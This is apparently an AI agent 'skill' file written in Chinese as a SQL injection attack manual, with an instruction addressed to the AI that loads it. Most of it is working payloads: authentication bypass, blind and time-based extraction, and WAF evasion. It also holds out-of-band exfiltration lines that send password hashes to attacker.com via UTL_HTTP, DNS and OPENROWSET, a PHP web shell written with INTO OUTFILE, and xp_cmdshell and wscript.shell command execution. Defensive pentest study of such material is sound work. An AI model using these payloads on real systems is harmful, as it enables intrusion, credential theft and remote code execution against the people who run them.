---
name: sqli-sql-injection
description: >-
  SQL 注入攻击手册。当输入进入 SQL 查询、认证逻辑、排序、过滤、报表或特定数据库的盲注与带外执行路径时使用。
---

# SKILL: SQL 注入 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 高级 SQLi 技术。假定已知 UNION/报错/布尔盲注基础。聚焦：分数据库利用、带外外带、二阶注入、参数化查询绕过场景、过滤器规避以及升级到操作系统。对于真实世界 CVE 案例、SMB/DNS OOB 外带、INSERT/UPDATE 注入模式及框架特定利用（ThinkPHP、Django GIS），加载配套的 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) — 当后端是 **Java + Jackson** 且你的 SQL 关键字被 WAF 拦截时 — Jackson 的 `charToHex` 表以 `ch & 0xFF` 为索引，因此像 `丰` (U+4E30) 这样的 Unicode 字符会解析为十六进制数字 `0`（位于 `\uXXXX` 转义序列内），从而让你夹带 `UNION`、`SELECT`、`1` 等而 WAF 完全看不到它们

## 1. 快速开始

### 扩展场景

当你需要以下内容时，也加载 [SCENARIOS.md](./SCENARIOS.md)：
- 通过 `LOAD_FILE` + UNC 路径的 SMB 带外外带（Windows MySQL）
- KEY 注入 / URI 注入 / 非参数注入点
- INSERT/DELETE/UPDATE 语句注入差异
- ThinkPHP5 数组键注入（`updatexml` 报错注入）
- Django GIS Oracle `utl_inaddr.get_host_name` CVE
- ORDER BY / LIMIT 注入技术

### 高级参考

当你需要以下内容时，也加载 [SQLMAP_ADVANCED.md](./SQLMAP_ADVANCED.md)：
- SQLMap tamper 脚本矩阵与 WAF 绕过 tamper 链配方（space2comment、between、charencode 等）
- `--technique`、`--risk`/`--level` 组合，以及用于二阶注入的 `--second-url`
- 通过 SQLMap 的 `--os-shell` / `--os-pwn` 操作系统级利用
- INSERT/UPDATE/DELETE 注入模式与数据外带示例
- GraphQL + SQL 注入（批量查询、嵌套字段注入、mutation 注入）
- 特定数据库高级函数：PostgreSQL 美元符引用、MSSQL 链接服务器、Oracle DBMS_PIPE/DBMS_SCHEDULER

如果你只确认了一个可疑的 SQL sink，不要先加载额外的 payload 技能；先在此完成第一轮验证。

### 第一轮 payload 家族

| 情况 | 起始尝试 | 原因 |
|---|---|---|
| 登录或布尔分支 | `' or 1=1--` | 在认证或条件检查上快速获得信号 |
| 数字型参数 | `1 or 1=1` | 避免依赖引号 |
| ORDER BY / 排序 | `1,2,3` 然后 `1 desc--` | 适合结构探测 |
| 可见 SQL 报错 | `'` 然后 DBMS 特定报错探针 | 报错文本给出 DBMS 线索 |
| 无可见输出 | 时间型 payload | 盲注目标的稳定兜底 |
| 严格过滤 / WAF | polyglot 或无空白变体 | 扩大解析器混淆面 |

### 小巧稳定的首轮集合

```text
'
' or 1=1--
' or '1'='1'--
1 or 1=1
') or ('1'='1
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
'||(SELECT pg_sleep(5))--
1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)
' order by 1--
' union select null--
```

### DBMS 路由提示

| 线索 | 可能的 DBMS | 好的下一步 |
|---|---|---|
| `You have an error in your SQL syntax` | MySQL | 尝试 `SLEEP()` 和 `@@version` |
| `Microsoft OLE DB Provider` | MSSQL | 尝试 `WAITFOR DELAY` |
| `PG::` / `PostgreSQL` | PostgreSQL | 尝试 `pg_sleep()` |
| `ORA-` 前缀 | Oracle | 转向带外或 XML 特性 |
| SQLite 报错、本地应用 | SQLite | 聚焦布尔/UNION 和文件后端行为 |

---

## 1. 检测 — 微妙指标

多数 SQLi 是通过**行为差异**而非报错发现的：

| 信号 | 含义 |
|---|---|
| 页面在 `'` 与 `''` 下加载不同 | 字符串上下文注入点 |
| 数字：`1` vs `1-1` vs `2-1` 返回相同 | 算术被求值 |
| 条件中 `1=1` vs `1=2` 改变结果 | 布尔型注入 |
| SELECT 配合 ORDER BY N：列数枚举 | UNION 准备 |
| 时间延迟：`'; WAITFOR DELAY '0:0:5'--` | 盲注/时间型 |
| `'` 上 500 错误，`''` 上 200 | 未处理异常 = SQLi |
| HTTP 响应大小不同 | 布尔盲注指标 |

**关键**：在所有参数类型中测试 — URL 查询、POST 正文、JSON 字段、XML 值、HTTP 头（X-Forwarded-For、User-Agent、Referer、Cookie 值）。

---

## 2. 数据库指纹识别

```sql
-- MySQL
VERSION()              -- returns version string
@@datadir              -- data directory
@@global.secure_file_priv  -- file read restriction

-- MSSQL
@@VERSION              -- includes "Microsoft SQL Server"
DB_NAME()              -- current database
USER_NAME()            -- current user

-- Oracle
v$version              -- SELECT banner FROM v$version WHERE ROWNUM=1
sys.database_name      -- current db (alternative)
user                   -- current Oracle user

-- PostgreSQL
version()              -- returns version
current_database()     -- current db
current_user           -- current user
```

**基于报错的指纹**：注入 `'` 并读取报错消息格式。MySQL 报错与 Oracle/MSSQL 不同。

---

## 3. 基于 UNION 的数据提取

**列数确定**：
```sql
ORDER BY 1--
ORDER BY 2--
ORDER BY N--   ← until error = N-1 columns
```

**列类型探测**（NULL 最安全）：
```sql
UNION SELECT NULL,NULL,NULL--
UNION SELECT 'a',NULL,NULL--  ← find string column
```

**数据库特定字符串拼接**（当列只接受 int 时需要）：
```sql
-- MySQL
CONCAT(username,0x3a,password)

-- MSSQL
username+'|'+password

-- Oracle
username||'|'||password

-- PostgreSQL
username||':'||password
```

---

## 4. 盲注 — 推断技术

### 布尔盲注（条件响应差异）
```sql
-- Does first char of username = 'a'?
' AND SUBSTRING(username,1,1)='a'--
' AND ASCII(SUBSTRING(username,1,1))>96--

-- Oracle
' AND SUBSTR((SELECT username FROM users WHERE rownum=1),1,1)='a'--

-- MSSQL
' AND SUBSTRING((SELECT TOP 1 username FROM users),1,1)='a'--
```

### 时间盲注（无响应差异）
```sql
-- MSSQL (most reliable)
'; IF (SUBSTRING(username,1,1)='a') WAITFOR DELAY '0:0:5'--

-- MySQL
' AND IF(SUBSTRING(username,1,1)='a',SLEEP(5),0)--

-- Oracle
' AND 1=(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '1' END FROM dual)--
-- Oracle sleep alternative (no SLEEP):
' AND 1=UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual))--

-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

---

## 5. 带外（OOB）外带 — 关键

当盲注没有时间/布尔指示，或批量查询无法内联返回数据时使用。

### MSSQL — OpenRowSet（需要 SQLOLEDB，出站 TCP）
```sql
'; INSERT INTO OPENROWSET(
  'SQLOLEDB',
  'DRIVER={SQL Server};SERVER=attacker.com,80;UID=sa;PWD=pass',
  'SELECT * FROM foo'
) VALUES (@@version)--

-- Exfiltrate table data:
'; INSERT INTO OPENROWSET(
  'SQLOLEDB',
  'DRIVER={SQL Server};SERVER=attacker.com,80;UID=sa;PWD=pass',
  'SELECT * FROM foo'
) SELECT TOP 1 username+':'+password FROM users--
```
使用 **80 或 443 端口**绕过防火墙出站限制。

### Oracle — UTL_HTTP（数据放在 URL 路径中的 HTTP GET）
```sql
'+UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT username FROM all_users WHERE ROWNUM=1))--
```
Oracle 的 UTL_HTTP 支持代理 — 可通过企业代理外带！

### Oracle — UTL_INADDR（DNS 外带 — 常绕过 HTTP 限制）
```sql
'+UTL_INADDR.GET_HOST_NAME((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com')--
```
攻击者看到：`HASH_VALUE.attacker.com` DNS 查询 → 读取密码哈希。

### Oracle — UTL_SMTP / UTL_TCP
```sql
-- Email large data dumps:
UTL_SMTP.SENDMAIL(...)  -- send query results via email

-- Raw TCP socket:
UTL_TCP.OPEN_CONNECTION('attacker.com', 80)
```

### MySQL — 通过 LOAD_FILE 的 DNS（Windows + UNC 路径）
```sql
SELECT LOAD_FILE('\\\\attacker.com\\share')
-- Triggers DNS lookup before connection attempt
-- Works on Windows hosts with outbound SMB
```

### MySQL — INTO OUTFILE（带内文件系统写入）
```sql
SELECT "<?php system($_GET['c']); ?>" INTO OUTFILE '/var/www/html/shell.php'
-- Requirements: FILE privilege, writable web root, secure_file_priv=''
```

---

## 6. 提权 — 操作系统命令执行

### MSSQL — xp_cmdshell（如果已启用，或具备 sysadmin 权限）
```sql
'; EXEC xp_cmdshell('whoami')--

-- Enable if disabled (requires sysadmin):
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE--
```

### MySQL — UDF（用户定义函数）
将恶意共享库写入文件系统，然后 `CREATE FUNCTION ... SONAME`。

### Oracle — Java 存储过程
```sql
-- Create Java class:
EXEC dbms_java.grant_permission('SCOTT','SYS:java.io.FilePermission','<<ALL FILES>>','execute');
-- Then exec OS commands via Java Runtime
```

---

## 7. 二阶注入

**概念**：用户输入被安全存储（参数化），但稍后被**当作可信数据检索**并拼接进新查询而未重新消毒。

**示例攻击流程**：
1. 注册用户名：`admin'--`
2. 应用将其安全插入 users 表
3. 密码修改函数从会话获取用户名（可信！）并构造：
   ```sql
   UPDATE users SET password='newpass' WHERE username='admin'--'
   ```
4. 注释剥离条件 → 更新 **admin 的**密码

**关键洞察**：任何读取已存储数据并将其用于新 DB 查询的应用函数都是二阶候选。审查：密码修改、资料更新、针对用户数据的管理操作。

---

## 8. 参数化查询绕过场景

参数化查询在以下情况下并不能阻止 SQLi：

1. **表/列名由用户控制** — 参数无法参数化标识符：
   ```sql
   -- UNSAFE even with params:
   "SELECT * FROM " + tableName + " WHERE id = ?"
   ```
   缓解：对表/列名做白名单校验。

2. **部分参数化** — 部分字段拼接，其他字段参数化：
   ```sql
   "SELECT * FROM users WHERE type='" + userType + "' AND id=?"
   -- userType not parameterized → injection
   ```

3. **IN 子句** 带动态数量（ORM 中的常见错误）：
   ```sql
   SELECT * FROM items WHERE id IN (1, 2, ?)  -- only last is parameterized
   ```

4. **二阶** — 从 DB 检索的数据被假定干净，未经参数化便复用于查询。

---

## 9. 过滤器规避技术

### 注释注入（打断关键字）
```sql
SEL/**/ECT
UN/**/ION
1 UN/**/ION ALL SEL/**/ECT NULL--
```

### 大小写变化
```sql
UnIoN SeLeCt
```

### URL 编码
```sql
%55NION  -- U
%53ELECT -- S
```

### 空白替代
```sql
SELECT/**/username/**/FROM/**/users
SELECT%09username%09FROM%09users  -- tab
SELECT%0ausername%0aFROM%0ausers  -- newline
```

### 字符串构造（绕过字面字符串检测）
```sql
-- MySQL concatenation without quotes:
CHAR(117,115,101,114,110,97,109,101)  -- 'username'

-- Oracle:
CHR(117)||CHR(115)||CHR(101)||CHR(114)

-- MSSQL:
CHAR(117)+CHAR(115)+CHAR(101)+CHAR(114)
```

---

## 10. 数据库元数据提取

### MySQL
```sql
SELECT schema_name FROM information_schema.schemata
SELECT table_name FROM information_schema.tables WHERE table_schema=database()
SELECT column_name FROM information_schema.columns WHERE table_name='users'
```

### MSSQL
```sql
SELECT name FROM master..sysdatabases
SELECT name FROM sysobjects WHERE xtype='U'  -- user tables
SELECT name FROM syscolumns WHERE id=OBJECT_ID('users')
```

### Oracle
```sql
SELECT owner,table_name FROM all_tables
SELECT column_name FROM all_tab_columns WHERE table_name='USERS'
SELECT username,password FROM dba_users  -- requires DBA
```

### PostgreSQL
```sql
SELECT datname FROM pg_database
SELECT tablename FROM pg_tables WHERE schemaname='public'
SELECT column_name FROM information_schema.columns WHERE table_name='users'
```

---

## 11. 存储过程滥用

### MSSQL — sp_OAMethod（COM 自动化）
```sql
DECLARE @o INT
EXEC sp_OACreate 'wscript.shell', @o OUT
EXEC sp_OAMethod @o, 'run', NULL, 'cmd.exe /c whoami > C:\out.txt'
```

### Oracle — DBMS_LDAP（出站 LDAP = DNS 外带）
```sql
SELECT DBMS_LDAP.INIT((SELECT password FROM dba_users WHERE username='SYS')||'.attacker.com',389) FROM dual
```

---

## 12. 快速参考 — 注入测试字符串

```
'                          -- break string context
''                         -- escaped quote (test handling)
' OR 1=1--                 -- auth bypass attempt  
' OR 'a'='a               -- alternate auth bypass
'; SELECT 1--             -- statement termination
' UNION SELECT NULL--     -- UNION test
' AND 1=1--               -- boolean true
' AND 1=2--               -- boolean false (different response → injectable)
1; WAITFOR DELAY '0:0:3'-- -- MSSQL time delay
1 AND SLEEP(3)--          -- MySQL time delay
1 AND 1=dbms_pipe.receive_message(('a'),3)-- -- Oracle time delay
```

---

## 13. WAF 绕过矩阵

| 技术 | 被拦截 | 绕过 |
|---|---|---|
| 空格被过滤 | `SELECT * FROM` | `SELECT/**/*//**/FROM`, `SELECT%0a*%0aFROM` |
| 逗号被过滤 | `UNION SELECT 1,2,3` | `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c` |
| 引号被过滤 | `'admin'` | `0x61646D696E` (hex), `CHAR(97,100,109,105,110)` |
| OR/AND 被过滤 | `OR 1=1` | <code>&#124;&#124;1=1</code>, `&&1=1`, `DIV 0` |
| = 被过滤 | `id=1` | `id LIKE 1`, `id REGEXP '^1$'`, `id IN (1)`, `id BETWEEN 1 AND 1` |
| SELECT 被过滤 | | 使用 `handler`（MySQL）、`PREPARE`+hex，或堆叠查询 |
| information_schema 被过滤 | | `mysql.innodb_table_stats`, `sys.schema_table_statistics` |

额外的 WAF 绕过模式：

- Polyglot: `SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/`
- 路由注入：`1' UNION SELECT 0x(inner_payload_hex)-- -`，其中内部 payload 是另一个经过十六进制编码的完整查询
- 二阶：注入到存储中，稍后数据被用于另一查询时触发
- PDO 模拟预处理：当 `PDO::ATTR_EMULATE_PREPARES=true` 时，即使代码看起来参数化，堆叠查询也可用

---

## 14. WAF 绕过矩阵

### 无空格绕过
```sql
SELECT/**/username/**/FROM/**/users
SELECT(username)FROM(users)
```

### 无逗号绕过
```sql
-- UNION with JOIN instead of comma:
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c
-- SUBSTRING alternative: SUBSTRING('abc' FROM 1 FOR 1)
-- LIMIT alternative: LIMIT 1 OFFSET 0
```

### Polyglot 注入
```sql
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

### 路由注入
```sql
-- First query returns string used as input to second query:
' UNION SELECT CONCAT(0x222c,(SELECT password FROM users LIMIT 1))--
-- The returned value becomes part of another SQL context
```

### 二阶注入
```
-- Step 1: Register username: admin'--
-- Step 2: Trigger password change (uses stored username in SQL)
-- UPDATE users SET password='new' WHERE username='admin'--'
```

### PDO / 预处理语句边缘情况
```php
// Unsafe even with PDO when query structure is dynamic:
$pdo->query("SELECT * FROM " . $_GET['table']);
// Or when using emulated prepares with multi-query:
$pdo->setAttribute(PDO::ATTR_EMULATE_PREPARES, true);
```

### 入口点检测（Unicode 技巧）
```
U+02BA ʺ (modifier letter double prime) → "
U+02B9 ʹ (modifier letter prime) → '
%%2727 → %27 → '
```
